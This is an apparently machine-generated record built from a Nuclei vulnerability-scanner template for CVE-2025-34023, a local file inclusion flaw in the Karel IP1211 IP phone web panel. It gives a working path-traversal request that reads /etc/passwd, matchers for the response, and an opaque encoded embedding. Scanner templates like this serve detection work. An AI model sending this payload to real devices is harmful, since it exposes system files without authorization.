# Slot: 714db40aa4fe3dff
## Domain
security/nuclei/high

## Invariant
Karel IP Phone IP1211 Web Management Panel - Local File Inclusion

## Context
tags: cve, cve2025, karel, lfi, vkev, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2025/CVE-2025-34023.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/cgi-bin/cgiServer.exx?page=../../../../../../../../../../../etc/passwd']

## Gate
- regex part=body values=['root:[x*]:0:0'] cond=or
- status part=body values=[200] cond=or

## Embedding
+OT37hjmDRHvAwf9FfgA+wf/BQMF7RX79wH17wjFEQT/AAb4+vQDDPsJAPzu7xD/AP0R+O0QA/EcBPsMFgTDFQ8N9fkCAvASCB8CEQED7Pf/BwLy9Qv7DRP4AQUg/ez8Fvb3f+T19OwFDPD0EgUSDQvfH+kI+wAMAvQV9g0LDQ4WFv0NAQoI9/n7AesD+fMJDBvm/wTk+hnxD/3vHAf5Egf78T/z0vYQDeTz/gME7/n4EvMD6wL/DwP69wUM/9YFBwEK/vX+/N4xEAgN3fzk9AcE/wkS7+kB8RQc/vcO7Zj59vX28fgM9fcREvryHPgg7vgS9vXoABv3LPkL5gwX/OMU9wEoEgYAAAPhDQH9+BDt+gMBGRb87PYCCgn6++oPCPvwFwoIGgT99gcNBAECAfME+QQLFg8VDPz7BPMc85oDDhUDBRbw1wT+BPnxARYY9QXyDfk5+gAG/gD7C/n7CwEKBAT49u3vAuwH9PDr9hHxCOX9BhYAAOH2CQr6FAbu

## Metadata
- source: marked
- severity: high
